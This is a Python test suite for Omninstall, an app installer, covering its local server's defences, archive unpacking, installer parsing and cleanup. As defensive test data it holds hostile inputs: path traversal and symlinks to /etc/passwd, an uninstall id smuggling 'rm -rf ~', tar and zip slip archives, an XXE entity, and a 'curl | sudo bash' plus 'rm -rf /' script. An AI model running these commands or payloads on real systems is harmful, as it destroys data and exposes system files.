#!/usr/bin/env python3
# Copyright © 2026 Qhero (https://qhero.net) · No warranty · Additional terms (GPL section 7): LEGAL.md
# SPDX-License-Identifier: GPL-3.0-or-later
"""Omninstall tests: security, safe unpacking, file formats, core, store.

    python3 tests/test_omninstall.py              # offline, a few seconds, touches nothing of yours
    OMNINSTALL_NET=1 python3 tests/test_omninstall.py  # also the tests that need the internet
    python3 tests/test_omninstall.py -k Seguridad # one group

Everything is written to a throw-away folder (in RAM when /dev/shm exists): no file of the
user, no menu entry and no package is ever touched. Nothing downloaded is ever executed.
"""
import ast
import atexit
import builtins
import http.client
import contextlib
import errno
import functools
import glob
import importlib.machinery
import importlib.util
import io
import json
import os
import plistlib
import re
import shlex
import shutil
import signal
import socket
import sqlite3
import stat
import struct
import subprocess
import symtable
import sys
import tarfile
import tempfile
import threading
import time
import types
import unittest
from unittest import mock
import zipfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
RUNTIME = os.environ.get("XDG_RUNTIME_DIR")
RAM = [d for d in ("/dev/shm", RUNTIME or "") if os.path.isdir(d) and not os.statvfs(d).f_flag & os.ST_NOEXEC]
TMP = Path(tempfile.mkdtemp(prefix="omninstall-test-", dir=(RAM or [None])[0]))   # in RAM, where the fake programs of the tests can run
atexit.register(shutil.rmtree, TMP, True)   # also when this file is only imported
for k, sub in (("OMNINSTALL_HOME", "home"), ("OMNINSTALL_CACHE", "cache"), ("OMNINSTALL_MENU", "menu"), ("OMNINSTALL_BIN", "bin"), ("XDG_RUNTIME_DIR", "run")):
    os.environ[k] = str(TMP / sub)
os.environ["OMNINSTALL_IDLE"] = "0"
os.environ.setdefault("XAUTHORITY", os.path.expanduser("~/.Xauthority"))    # the window tests still find your screen
os.environ["HOME"] = str(TMP / "you")   # what the tests create and delete in «the home» (Downloads, the Trash…) is never yours
(TMP / "you").mkdir()
os.environ["LIBVA_DRIVER_NAME"] = "none"   # a new home makes GStreamer probe the video driver again, and old Intel ones crash: a core dump on your disk
for k in ("XDG_DATA_HOME", "XDG_CACHE_HOME", "XDG_CONFIG_HOME", "XDG_STATE_HOME"):
    os.environ.pop(k, None)
(TMP / "nobody").mkdir()
for k in ("pkexec", "sudo", "doas"):    # no test ever asks for your password, whatever it runs
    (TMP / "nobody" / k).write_text(f"#!/bin/sh\necho 'a test wanted to use {k}' >&2\nexit 126\n")
    (TMP / "nobody" / k).chmod(0o755)
os.environ["PATH"] = f"{TMP / 'nobody'}:{os.environ.get('PATH', '/usr/bin:/bin')}"
sys.dont_write_bytecode = True
sys.path.insert(0, str(ROOT / "backend"))

import android    # noqa: E402
import apple      # noqa: E402
import core       # noqa: E402
import diagnoser  # noqa: E402
import drivers    # noqa: E402
import formats    # noqa: E402
import i18n       # noqa: E402
import inspector  # noqa: E402
import jail       # noqa: E402
import links      # noqa: E402
import linux      # noqa: E402
import server     # noqa: E402
import store      # noqa: E402
import system     # noqa: E402
import uninstaller  # noqa: E402
import upkeep     # noqa: E402
sys.path.insert(1, str(ROOT / "tests"))
import idiomas    # noqa: E402

NET = os.environ.get("OMNINSTALL_NET") == "1"
needs_box = unittest.skipUnless(jail.bwrap(), "aquí bubblewrap no funciona o está prohibido: actívalo instalando algo de Windows con Omninstall")


class Ctx:
    """Stand-in for a running job."""
    def __init__(self):
        self.lines, self.data, self.result, self.terminal, self.undo, self.after, self.notes, self.source = [], {}, None, False, [], [], [], None

    def log(self, s):
        self.lines.append(s)

    def check(self):
        pass

    def progress(self, *a):
        pass


def load_cli():
    """bin/omninstall as a module."""
    loader = importlib.machinery.SourceFileLoader("omninstall_cli", str(ROOT / "bin/omninstall"))
    cli = importlib.util.module_from_spec(importlib.util.spec_from_loader("omninstall_cli", loader))
    loader.exec_module(cli)
    return cli


def set_registry(d):
    """Leave the list of installed apps exactly like this."""
    core.Registry._change(lambda now: (now.clear(), now.update(d)) and None)


def tar_bytes(members):
    """members: list of (TarInfo kwargs, data or None)."""
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as t:
        for kw, data in members:
            ti = tarfile.TarInfo(kw.pop("name"))
            for k, v in kw.items():
                setattr(ti, k, v)
            if data is not None:
                ti.size = len(data)
            t.addfile(ti, io.BytesIO(data) if data is not None else None)
    buf.seek(0)
    return buf


# --------------------------------------------------------------------------- security of the local server
class TestSeguridad(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.srv = server.make_server(0)
        cls.port = cls.srv.server_port
        server.write_run(cls.port)
        threading.Thread(target=cls.srv.serve_forever, daemon=True).start()

    @classmethod
    def tearDownClass(cls):
        cls.srv.shutdown()
        cls.srv.server_close()

    def req(self, method, path, body=None, headers=None, token=True):
        c = http.client.HTTPConnection("127.0.0.1", self.port, timeout=90)   # a busy PC is slow, not wrong
        h = {"Host": f"127.0.0.1:{self.port}"}
        if token:
            h["X-Omninstall-Token"] = server.TOKEN
        if body is not None and not isinstance(body, bytes):
            body = json.dumps(body).encode()
            h["Content-Type"] = "application/json"
        h.update(headers or {})
        c.request(method, path, body=body, headers=h)
        r = c.getresponse()
        data = r.read()
        c.close()
        try:
            data = json.loads(data)
        except ValueError:
            pass
        return r.status, data, r

    def test_sin_token_401(self):
        self.assertEqual(self.req("GET", "/api/info", token=False)[0], 401)

    def test_token_falso_401(self):
        self.assertEqual(self.req("GET", "/api/info", token=False, headers={"X-Omninstall-Token": "x" * 43})[0], 401)

    def test_host_ajeno_403(self):   # DNS rebinding
        self.assertEqual(self.req("GET", "/api/info", headers={"Host": "evil.example"})[0], 403)
        self.assertEqual(self.req("GET", "/", token=False, headers={"Host": "evil.example"})[0], 403)

    def test_origin_ajeno_403(self):
        self.assertEqual(self.req("POST", "/api/ticket", {}, headers={"Origin": "https://evil.example"})[0], 403)

    def test_cross_site_403(self):
        self.assertEqual(self.req("GET", "/api/info", headers={"Sec-Fetch-Site": "cross-site"})[0], 403)

    def test_no_hay_api_exec(self):
        for p in ("/api/exec", "/api/run", "/api/shell"):
            self.assertEqual(self.req("POST", p, {"cmd": "id"})[0], 404, p)

    def test_ticket_un_solo_uso(self):
        s, d, _ = self.req("POST", "/api/ticket", {})
        self.assertEqual(s, 200)
        ok = self.req("POST", "/api/hello", {}, headers={"X-Omninstall-Ticket": d["ticket"]}, token=False)
        self.assertEqual(ok[0], 200)
        self.assertEqual(ok[1]["token"], server.TOKEN)
        self.assertEqual(self.req("POST", "/api/hello", {}, headers={"X-Omninstall-Ticket": d["ticket"]}, token=False)[0], 401)
        self.assertEqual(self.req("POST", "/api/hello", {}, headers={"X-Omninstall-Ticket": "inventado"}, token=False)[0], 401)

    def test_ticket_pide_token(self):
        self.assertEqual(self.req("POST", "/api/ticket", {}, token=False)[0], 401)

    def test_cabeceras(self):
        s, _d, r = self.req("GET", "/", token=False)
        self.assertEqual(s, 200)
        csp = r.getheader("Content-Security-Policy")
        self.assertIn("script-src 'self'", csp)
        self.assertNotIn("unsafe-eval", csp)
        self.assertEqual(r.getheader("X-Frame-Options"), "DENY")
        self.assertEqual(r.getheader("X-Content-Type-Options"), "nosniff")
        self.assertIsNone(r.getheader("Access-Control-Allow-Origin"))

    def test_no_sale_de_ui(self):
        for p in ("/../backend/core.py", "/%2e%2e/backend/core.py", "/..%2fbackend/core.py", "//etc/passwd", "/../../../../etc/passwd"):
            self.assertIn(self.req("GET", p, token=False)[0], (403, 404), p)

    def test_otro_usuario_del_pc_no_entra(self):
        """The kernel says who is at the other end: only you (or root), even with a good ticket."""
        c = socket.create_connection(("127.0.0.1", self.port), timeout=5)
        try:
            self.assertEqual(server.whose(c.getsockname(), c.getpeername()), os.getuid())
            self.assertIsNone(server.whose(("127.0.0.1", 1), ("127.0.0.1", 2)))
        finally:
            c.close()
        s6 = socket.socket(socket.AF_INET6)
        with s6:
            with contextlib.suppress(OSError):               # without IPv6 there is nothing to try
                s6.connect(("::ffff:127.0.0.1", self.port))
                self.assertEqual(server.whose(("127.0.0.1", s6.getsockname()[1]), ("127.0.0.1", self.port)), os.getuid())
        self.assertEqual(self.req("GET", "/api/ping")[0], 200)
        for other in (os.getuid() + 1, None):
            with unittest.mock.patch.object(server, "whose", lambda *a, other=other: other), self.assertRaises((OSError, http.client.HTTPException)):
                self.req("GET", "/api/ping")

    def test_ficheros_de_arranque_privados(self):
        run = server.RUN
        self.assertEqual(stat.S_IMODE(run.stat().st_mode), 0o700)
        self.assertEqual(stat.S_IMODE((run / "server.json").stat().st_mode), 0o600)

    def test_subida_con_nombre_peligroso(self):
        s, d, _ = self.req("PUT", "/api/upload?name=../../.bashrc", b"hola", headers={"Content-Type": "application/octet-stream"})
        self.assertEqual(s, 200, d)
        files = list((core.CACHE / "uploads").rglob("*"))
        self.assertTrue(all(core.CACHE / "uploads" in f.parents for f in files))
        self.assertFalse((TMP / ".bashrc").exists())

    def test_subida_cortada_no_deja_nada(self):
        """A copy that was cut off, or that did not fit, stayed on the disk; and what was left of it passed for the next request."""
        kept = lambda: set((core.CACHE / "uploads").glob("*"))   # noqa: E731
        before = kept()
        head = (f"PUT /api/upload?name=a.deb HTTP/1.1\r\nHost: 127.0.0.1:{self.port}\r\nX-Omninstall-Token: {server.TOKEN}\r\n"
                "Content-Type: application/octet-stream\r\nContent-Length: 500000\r\n\r\n").encode()
        for gone in (False, True):
            with socket.create_connection(("127.0.0.1", self.port), 10) as s:
                s.sendall(head + b"x" * 100_000)
                if gone:   # the window was closed
                    time.sleep(0.2)
                    self.assertGreater(len(kept()), len(before))
                    s.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("ii", 1, 0))
                else:
                    s.shutdown(socket.SHUT_WR)
                    said = b"".join(iter(lambda: s.recv(65536), b""))
                    self.assertIn(b"Connection: close", said)
            end = time.time() + 5
            while kept() != before and time.time() < end:
                time.sleep(0.02)
            self.assertEqual(kept(), before, gone)
        with unittest.mock.patch.object(shutil, "disk_usage", lambda p: unittest.mock.Mock(free=10)):
            s, d, r = self.req("PUT", "/api/upload?name=a.deb", b"x" * 3_000_000, headers={"Content-Type": "application/octet-stream"})
        self.assertEqual((s, r.getheader("Connection"), kept()), (400, "close", before), d)
        self.assertIn("espacio", d["error"]["es"])

    def test_office_ajeno_sin_piezas_nuevas(self):
        saved = core.Registry.all()
        self.addCleanup(set_registry, saved)
        set_registry({"o": {"id": "o", "name": "Office", "kind": "adopted", "prefix": "/x", "paths": []}})
        self.assertEqual([(e["id"], e["components"]) for e in self.req("GET", "/api/apps")[1]["apps"]], [("o", False)])
        self.assertEqual(self.req("POST", "/api/apps/component", {"id": "o", "key": next(iter(server.windows.COMPONENTS))})[0], 400)

    def test_ficha_inexistente(self):
        self.assertIn(self.req("GET", "/api/subject/0123456789abcdef")[0], (400, 404))
        s, d, _ = self.req("POST", "/api/install", {"subject": "0123456789abcdef", "route": "x"})
        self.assertIn(s, (400, 404))

    def test_quitar_solo_nombres_validos(self):
        for old in ("/api/remove", "/api/apps/remove"):   # the old ways without preview are gone
            self.assertEqual(self.req("POST", old, {"kind": "native", "pkg": "vlc"})[0], 404)
        s, d, _ = self.req("POST", "/api/uninstall/preview", {"id": "pkg:a;rm -rf ~"})
        self.assertEqual(s, 400)
        s, d, _ = self.req("POST", "/api/uninstall/run", {"token": "0" * 24, "leftovers": ["/etc", "../.."]})
        self.assertEqual(s, 400)
        self.assertEqual(self.req("GET", "/api/inventory", token=False)[0], 401)

    def test_datos_de_otro_tipo(self):
        """A number where a list goes (or the other way round) is a wrong request, not an error of the app."""
        for path, key in (("local", "size"), ("clean", "ids"), ("clean", "paths"), ("refs", "refs"), ("uninstall/run", "leftovers"), ("apps/open", "program"), ("local", "name")):
            for bad in (7, -1, 1e300, "x", None, True, [[]], [None, 3], {"a": 1}):
                s, d, _ = self.req("POST", "/api/" + path, {"id": "no-existe", "token": "0" * 24, "name": "nada-de-nada.deb", key: bad})
                self.assertLess(s, 500, (path, key, bad, d))

    def test_nombre_que_no_es_utf8(self):
        """«año.deb» from an old system (Latin-1): the answer could not be written and the window waited for ever. The name is read, and its path comes back as it was."""
        d = Path(tempfile.mkdtemp(dir=TMP))
        self.addCleanup(shutil.rmtree, d, True)
        p = str(d) + "/a\udcf1o.sh"
        with open(p, "w") as f:
            f.write("#!/bin/sh\necho hola\n")
        s, r, _ = self.req("POST", "/api/open", {"path": p})
        self.assertEqual((s, r["card"]["name"], r["card"]["file"], r["card"]["path"]), (200, "año", "año.sh", p))
        s, r, _ = self.req("POST", "/api/open", {"path": "/\ud800"})
        self.assertEqual((s, "No existe" in r["error"]["es"]), (400, True))

    def test_cuerpo_gigante(self):
        """It says no to what is announced, without waiting for it (sending it all raced with that no)."""
        s, _d, _ = self.req("POST", "/api/refs", b"{}", headers={"Content-Type": "application/json", "Content-Length": "1100002"})
        self.assertEqual(s, 400)

    def test_ajustes_de_donaciones(self):
        d = self.req("GET", "/api/info")[1]
        self.assertIn("donate", d)
        self.assertEqual((d["donate_hidden"], d["donate_due"]), (False, True))
        for bad in ({"donate_hidden": "sí"}, {"theme": "x"}, [True]):
            self.assertEqual(self.req("POST", "/api/settings", bad)[0], 400)
        self.assertEqual(self.req("POST", "/api/settings", {"donate_hidden": True}, token=False)[0], 401)
        self.assertEqual(self.req("POST", "/api/settings", {"donate_hidden": True})[0], 200)
        d = self.req("GET", "/api/info")[1]
        self.assertEqual((d["donate_hidden"], d["donate_due"]), (True, False))
        old = core.DONATE_URL
        try:
            core.DONATE_URL = "http://example.com/donar"    # only https pages
            self.assertEqual(self.req("GET", "/api/info")[1]["donate"], "")
            core.DONATE_URL = "https://example.com/donar"
            self.assertEqual(self.req("GET", "/api/info")[1]["donate"], "https://example.com/donar")
        finally:
            core.DONATE_URL = old
            core.settings(donate_hidden=False)

    def test_longitud_falsa(self):
        for n in ("-1", "abc"):
            self.assertEqual(self.req("POST", "/api/settings", b"{}", {"Content-Length": n})[0], 400)

    def test_info(self):
        s, d, _ = self.req("GET", "/api/info")
        self.assertEqual(s, 200)
        for k in ("distro", "arch", "manager", "session"):
            self.assertIn(k, d)


# --------------------------------------------------------------------------- unpacking never escapes its folder
class TestExtraccion(unittest.TestCase):
    def setUp(self):
        self.dest = Path(tempfile.mkdtemp(dir=TMP))

    def test_tar_normal(self):
        formats.extract_tar(tar_bytes([({"name": "app/bin/hola", "mode": 0o755}, b"#!/bin/sh\n")]), self.dest)
        f = self.dest / "app/bin/hola"
        self.assertTrue(f.is_file())

    def test_tar_slip(self):
        for bad in ("../fuera", "a/../../fuera", "../../../../tmp/fuera"):
            with self.assertRaises(core.OmninstallError, msg=bad):
                formats.extract_tar(tar_bytes([({"name": bad}, b"x")]), self.dest)
        self.assertFalse((self.dest.parent / "fuera").exists())
        formats.extract_tar(tar_bytes([({"name": "/etc/omninstall-test"}, b"x")]), self.dest)   # absolute: kept inside, like GNU tar
        self.assertTrue((self.dest / "etc/omninstall-test").exists())
        self.assertFalse(Path("/etc/omninstall-test").exists())

    def test_tar_enlace_fuera(self):
        with self.assertRaises(core.OmninstallError):
            formats.extract_tar(tar_bytes([({"name": "x", "type": tarfile.SYMTYPE, "linkname": "/etc/passwd"}, None)]), self.dest)
        with self.assertRaises(core.OmninstallError):
            formats.extract_tar(tar_bytes([({"name": "x", "type": tarfile.SYMTYPE, "linkname": "../../.."}, None)]), self.dest)

    def test_tar_escribir_a_traves_de_enlace(self):
        """A link to an inside folder is fine; a file through a link that leaves is not."""
        evil = tar_bytes([({"name": "d", "type": tarfile.SYMTYPE, "linkname": "."}, None), ({"name": "d/ok"}, b"1")])
        formats.extract_tar(evil, self.dest)
        self.assertTrue((self.dest / "ok").exists())

    def test_tar_enlaces_de_sistema_reenraizados(self):
        formats.extract_tar(tar_bytes([({"name": "usr/lib/a.so"}, b"x"), ({"name": "usr/lib/b.so", "type": tarfile.SYMTYPE, "linkname": "/usr/lib/a.so"}, None)]),
                            self.dest, root_links=True)
        link = self.dest / "usr/lib/b.so"
        self.assertTrue(link.is_symlink())
        self.assertFalse(os.readlink(link).startswith("/"))
        self.assertEqual(link.read_bytes(), b"x")

    def test_tar_sin_setuid(self):
        formats.extract_tar(tar_bytes([({"name": "su", "mode": 0o4755}, b"x")]), self.dest)
        self.assertFalse((self.dest / "su").stat().st_mode & (stat.S_ISUID | stat.S_ISGID))

    def test_zip_slip(self):
        z = self.dest.parent / "evil.zip"
        with zipfile.ZipFile(z, "w") as w:
            w.writestr("../fuera.txt", "x")
        with self.assertRaises(core.OmninstallError):
            formats.extract_zip(z, self.dest)

    def test_zip_barras_de_windows(self):
        z = self.dest.parent / "win.zip"
        with zipfile.ZipFile(z, "w") as w:
            w.writestr("..\\..\\fuera.txt", "x")
        with self.assertRaises(core.OmninstallError):
            formats.extract_zip(z, self.dest)


# --------------------------------------------------------------------------- reading installers without running them
def make_deb(path, control):
    def tgz(name, data):
        b = io.BytesIO()
        with tarfile.open(fileobj=b, mode="w:gz") as t:
            ti = tarfile.TarInfo(name)
            ti.size = len(data)
            t.addfile(ti, io.BytesIO(data))
        return b.getvalue()
    members = [("debian-binary", b"2.0\n"), ("control.tar.gz", tgz("./control", control.encode())), ("data.tar.gz", tgz("./usr/bin/hola", b"#!/bin/sh\n"))]
    with open(path, "wb") as f:
        f.write(b"!<arch>\n")
        for name, data in members:
            f.write(f"{name:<16}{0:<12}{0:<6}{0:<6}{100644:<8}{len(data):<10}`\n".encode())
            f.write(data + (b"\n" if len(data) % 2 else b""))


def make_pe(path, machine=0x8664, gui=True):
    dos = b"MZ" + b"\0" * 58 + struct.pack("<I", 64)
    opt = bytearray(240)
    opt[0:2] = b"\x0b\x02"
    opt[68:70] = struct.pack("<H", 2 if gui else 3)
    coff = struct.pack("<HHIIIHH", machine, 0, 0, 0, 0, len(opt), 0x22)
    Path(path).write_bytes(dos + b"PE\0\0" + coff + bytes(opt))


def tr_es(r):
    return r.title["es"]


class TestFormatos(unittest.TestCase):
    def test_deb(self):
        p = TMP / "hola_1.0_amd64.deb"
        make_deb(p, "Package: hola\nVersion: 1.0-2\nArchitecture: amd64\nDescription: Saluda\n Larga.\n")
        c = formats.deb_control(p)
        self.assertEqual((c["Package"], c["Version"], c["Architecture"]), ("hola", "1.0-2", "amd64"))
        self.assertIn("/usr/bin/hola", formats.deb_list(p))
        card = inspector.inspect(str(p))
        self.assertEqual((card["kind"], card["family"], card["name"], card["version"]), ("deb", "linux", "hola", "1.0-2"))
        self.assertEqual(len(card["sha256"]), 64)

    def test_instalador_que_solo_lo_dice_en_su_ficha(self):
        """7-Zip's own installer has no known mark: it was kept «as is» and the menu opened the installer every time."""
        import windows
        p = TMP / "7z2409.exe"
        make_pe(p)
        raw = bytearray(p.read_bytes())
        opt = 64 + 24
        raw[64 + 6:64 + 8] = struct.pack("<H", 1)                                       # one section, .rsrc, at the end of the file
        raw[opt + 112 + 16:opt + 112 + 24] = struct.pack("<II", 4096, 900)
        start = len(raw) + 40
        raw += b".rsrc\0\0\0" + struct.pack("<IIII", 900, 4096, 900, start) + b"\0" * 16
        for text, kind in (("7-Zip Installer", "7zip"), ("Paint Setup", "other"), ("mysetup.exe", "other"), ("Revo Uninstaller", None), ("7-Zip File Manager", None)):
            p.write_bytes(bytes(raw) + ("FileDescription\0\0" + text + "\0\0").encode("utf-16-le").ljust(900, b"\0"))
            i = formats.pe_info(p)
            self.assertEqual((i["strings"]["FileDescription"], i["installer"]), (text, kind))
        self.assertEqual(windows.SILENT["7zip"], ["/S"])

    def test_instalador_icarus(self):
        p = TMP / "ccsetup_online_setup.exe"      # CCleaner, Avast, AVG: Gen Digital's installer, silent with /silent
        make_pe(p)
        with open(p, "ab") as f:
            f.write(b"\0" * 64 + "ICARUS_IS_SILENT".encode("utf-16-le") + b"sfx-info/params/silent")
        self.assertEqual(formats.pe_info(p)["installer"], "icarus")
        import windows
        self.assertEqual(windows.SILENT["icarus"], ["/silent"])
        card = inspector.inspect(str(p))
        self.assertTrue(any("Gen Digital" in w["es"] for w in card["warnings"]))
        wine = next(r for r in windows.routes(card) if r.id == "wine")
        self.assertEqual(wine.level, "experimental")             # measured: it ends with 44003 on Wine

    def test_trabajo_fallido_no_deja_nada(self):
        (core.APPS / "previa").mkdir(parents=True, exist_ok=True)
        saved, undone = core.Registry.all(), []

        def step(ctx):
            for d in ("nueva", "registrada"):
                (core.APPS / d).mkdir(parents=True, exist_ok=True)
            core.ICONS.mkdir(parents=True, exist_ok=True)
            (core.ICONS / "nueva.png").write_bytes(b"x")
            core.MENU.mkdir(parents=True, exist_ok=True)
            (core.MENU / "omninstall-nueva.desktop").write_text("[Desktop Entry]")
            (core.MENU / "de-otro.desktop").write_text("[Desktop Entry]")   # not Omninstall's: never touched
            core.Registry.put("otra", name="Otra", kind="appimage", paths=[str(core.APPS / "registrada")])
            ctx.undo.append(lambda: undone.append(1))
            raise core.OmninstallError("falla", "fails")
        try:
            self.assertFalse(core.Job(core.T("x", "x"), [core.Step(core.T("x", "x"), fn=step)]).execute())
            self.assertEqual(undone, [1])
            self.assertFalse((core.APPS / "nueva").exists())
            self.assertFalse((core.ICONS / "nueva.png").exists())
            self.assertFalse((core.MENU / "omninstall-nueva.desktop").exists())
            self.assertTrue((core.MENU / "de-otro.desktop").exists())
            self.assertTrue((core.APPS / "previa").exists())           # it was there before the job
            self.assertTrue((core.APPS / "registrada").exists())       # an installed app uses it
        finally:
            set_registry(saved)
            for x in (core.APPS / "previa", core.APPS / "registrada"):
                shutil.rmtree(x, ignore_errors=True)
            (core.MENU / "de-otro.desktop").unlink(missing_ok=True)

    def test_winetricks_fijado_y_cache_privada(self):
        import windows
        seen, asked = {}, []
        with unittest.mock.patch.object(windows, "download", lambda c, url, dest, digest=None, **k: asked.append((url, digest)) or (Path(dest).parent.mkdir(parents=True, exist_ok=True), Path(dest).write_text(""), Path(dest))[2]), \
                unittest.mock.patch.object(windows, "wine_run", lambda ctx, prefix, argv, env, files=(), **k: seen.update(env)):
            windows.components_install(Ctx(), "/usr/bin/wine", TMP / "pfx", ["corefonts"])
        self.assertTrue(seen["W_CACHE"].startswith(str(core.WORK)))   # not ~/.cache/winetricks (135 MB stayed there)
        self.assertRegex(asked[0][1], r"^[0-9a-f]{64}$")              # it runs inside your Windows: never without a fingerprint
        self.assertIn(windows.WINETRICKS[0], asked[0][0])             # and never «the latest»

    @unittest.skipUnless(shutil.which("gpg"), "gpg")
    def test_firma_de_fdroid(self):
        home = TMP / "gpg"
        shutil.rmtree(home, ignore_errors=True)
        home.mkdir(mode=0o700)
        g = lambda *a: subprocess.run(["gpg", "--batch", "--homedir", str(home), "--pinentry-mode", "loopback", "--passphrase", "", *a], capture_output=True)
        g("--quick-gen-key", "Prueba <p@example.invalid>", "ed25519", "sign", "never")
        fpr = re.search(r"^fpr:+([0-9A-F]{40}):", g("--with-colons", "--list-keys").stdout.decode(), re.M)[1]
        key, apk = g("--armor", "--export", fpr).stdout, TMP / "a.apk"
        apk.write_bytes(b"PK original")
        asc = g("--armor", "--detach-sign", "--output", "-", str(apk)).stdout
        saved = store.fetch, store.FDROID_KEY
        store.fetch, store.FDROID_KEY = (lambda url, **k: key), fpr
        try:
            store.fdroid_verify(Ctx(), apk, asc)
            apk.write_bytes(b"PK changed")
            self.assertRaises(core.OmninstallError, store.fdroid_verify, Ctx(), apk, asc)   # a changed app is not installed
            apk.write_bytes(b"PK original")
            store.FDROID_KEY = "0" * 40
            self.assertRaises(core.OmninstallError, store.fdroid_verify, Ctx(), apk, asc)   # signed, but not by F-Droid
        finally:
            store.fetch, store.FDROID_KEY = saved
            subprocess.run(["gpgconf", "--homedir", str(home), "--kill", "all"], capture_output=True)
            shutil.rmtree(home, ignore_errors=True)

    @needs_box
    def test_instalador_colgado_con_el_programa_ya_puesto(self):
        import windows
        pfx = TMP / "pfx-colgado"
        exe = pfx / "drive_c/Program Files/App/app.exe"
        pfx.mkdir(exist_ok=True)   # make_prefix made it before
        script = f"mkdir -p '{exe.parent}' && printf MZ > '{exe}' && exec sleep 600"   # like Office: installed, then hangs at 94 %
        saved, t0 = windows.STUCK, time.time()
        windows.STUCK = (1, 0.5)
        try:
            windows.run_setup(Ctx(), ["/bin/sh", "-c", script], {"WINE": "/bin/sh", "WINESERVER": "/bin/true"}, pfx, None)
        finally:
            windows.STUCK = saved
        self.assertLess(time.time() - t0, 60)          # it did not wait for the 600 s
        self.assertTrue(exe.exists())

    def test_receta_de_office_desactiva_sppc(self):
        import windows
        runs = []
        saved = windows.make_prefix, windows.components_install, windows.office_engine, windows.free_gb, windows.wine_run
        windows.wine_run = lambda ctx, prefix, argv, *a, **k: runs.append([str(x) for x in argv])
        windows.make_prefix = windows.components_install = lambda *a, **k: None
        windows.office_engine, windows.free_gb = (lambda: "/usr/bin/wine"), (lambda *a: 100)
        try:
            prepare = next(s for s in windows.office_steps() if s.fn and "Windows" in s.title["en"])
            prepare.fn(Ctx())
        finally:
            windows.make_prefix, windows.components_install, windows.office_engine, windows.free_gb, windows.wine_run = saved
        self.assertIn(["/usr/bin/wine", "reg", "add", r"HKCU\Software\Wine\DllOverrides", "/v", "sppc", "/t", "REG_SZ", "/d", "", "/f"], runs)   # else Office hangs at 94 %

    def test_programa_de_dos(self):
        import windows
        src = TMP / "Mi Juego Largo.com"
        src.write_bytes(bytes([0xB4, 0x4C, 0xCD, 0x21]))
        saved = windows.which, windows.out
        windows.which, windows.out = (lambda *a: "/usr/bin/flatpak"), (lambda *a, **k: windows.DOSBOX)   # DOSBox already there
        try:
            steps = windows.dos_steps({"name": "Mi Juego", "file": src.name, "path": str(src)})
            steps[-1].fn(Ctx())
        finally:
            windows.which, windows.out = saved
        e = core.Registry.all()["dos.mi-juego"]
        self.assertTrue((Path(e["paths"][0]) / "MIJUEGOL.COM").exists())                # 8.3, what DOS understands
        self.assertEqual(e["launch"][-6:], ["-c", f'MOUNT C "{e["paths"][0]}"', "-c", "C:", "-c", "MIJUEGOL.COM"])   # the prompt stays
        core.Registry.drop("dos.mi-juego")
        shutil.rmtree(e["paths"][0], ignore_errors=True)
        Path(e["paths"][1]).unlink(missing_ok=True)

    def test_motor_sin_uso_se_borra(self):
        import windows
        for n in ("wine-1.0", "wine-2.0"):
            (core.ENGINES / n / "bin").mkdir(parents=True, exist_ok=True)
            (core.ENGINES / n / "bin/wine").write_text("")
        saved = core.Registry.all()
        try:
            (core.ENGINES / "lunaria").mkdir(exist_ok=True)
            (core.ENGINES / "winetricks").write_text("x")
            set_registry({"win.a": {"id": "win.a", "wine": str(core.ENGINES / "wine-2.0/bin/wine")},
                                 "android.b": {"id": "android.b", "launch": [str(core.ENGINES / "lunaria/lunaria"), "b.apk"]}})
            windows.drop_unused_engines(Ctx())
            self.assertFalse((core.ENGINES / "wine-1.0").exists())     # nobody uses it: 800 MB less
            self.assertFalse((core.ENGINES / "winetricks").exists())   # a tool no app mentions
            self.assertTrue((core.ENGINES / "wine-2.0").exists())      # an installed app still needs it
            self.assertTrue((core.ENGINES / "lunaria").exists())       # and this one, an Android game
            core.Registry.file().write_text("{roto", "utf-8")
            windows.drop_unused_engines(Ctx())
            self.assertTrue((core.ENGINES / "wine-2.0").exists())      # unreadable list: keep everything
        finally:
            set_registry(saved)
            shutil.rmtree(core.ENGINES / "wine-1.0", ignore_errors=True)
            shutil.rmtree(core.ENGINES / "wine-2.0", ignore_errors=True)
            shutil.rmtree(core.ENGINES / "lunaria", ignore_errors=True)

    def test_instalador_en_disco_ntfs(self):
        import windows
        self.assertIn(windows.fs_type(str(TMP)), ("tmpfs", "ext4", "btrfs", "xfs", "overlay", "zfs", "f2fs"))
        f = TMP / "programa.exe"
        f.write_bytes(b"MZ" + b"\0" * 100)
        self.assertEqual(windows.runnable(Ctx(), str(f)), str(f))  # on a Linux drive it runs where it is
        saved = windows.fs_type
        windows.fs_type = lambda path: "ntfs3"                     # Wine cannot map programs from there (c0000017)
        try:
            copy = windows.runnable(Ctx(), str(f))
        finally:
            windows.fs_type = saved
        self.assertTrue(copy.startswith(str(core.WORK)))
        self.assertEqual(Path(copy).read_bytes(), f.read_bytes())

    def test_pe(self):
        p = TMP / "setup.exe"
        make_pe(p)
        i = formats.pe_info(p)
        self.assertEqual(i["arch"], "x86_64")
        self.assertTrue(i["gui"])
        self.assertEqual(inspector.inspect(str(p))["family"], "windows")

    def test_elf_needed_sin_ejecutar(self):
        ls = "/bin/ls" if os.path.exists("/bin/ls") else sys.executable
        info = formats.elf_needed(ls)
        if info is None:
            self.skipTest("no ELF here")
        self.assertTrue(any(n.startswith("libc") for n in info["needed"]) or not info["needed"])
        self.assertIsNone(formats.elf_needed(__file__))

    def test_script_peligroso(self):
        p = TMP / "instala.sh"
        p.write_text("#!/bin/sh\ncurl -fsSL https://example.com/x | sudo bash\nrm -rf /\n")
        card = inspector.inspect(str(p))
        self.assertEqual(card["kind"], "script")
        self.assertTrue(card["warnings"])

    def test_detect_por_contenido(self):
        p = TMP / "foto.deb"          # the name lies: the bytes decide
        p.write_bytes(b"\x89PNG\r\n\x1a\n" + b"\0" * 64)
        self.assertNotEqual(inspector.detect(str(p)), "deb")


# --------------------------------------------------------------------------- every format of every system
def make_zip(path, files, stored=False):
    with zipfile.ZipFile(path, "w", zipfile.ZIP_STORED if stored else zipfile.ZIP_DEFLATED) as z:
        for n, d in files.items():
            z.writestr(n, d)
    return path


MANIFEST = """<?xml version="1.0"?><!DOCTYPE p [<!ENTITY e SYSTEM "file:///etc/passwd">]>
<Package><Identity Name="Acme.Notas" Version="1.2.3.0" ProcessorArchitecture="x64" Publisher="CN=Acme"/>
<Properties><DisplayName>Notas</DisplayName><PublisherDisplayName>Acme &e;</PublisherDisplayName></Properties>
<Applications><Application Id="App" Executable="Notas\\notas.exe" EntryPoint="Windows.FullTrustApplication"/></Applications></Package>"""


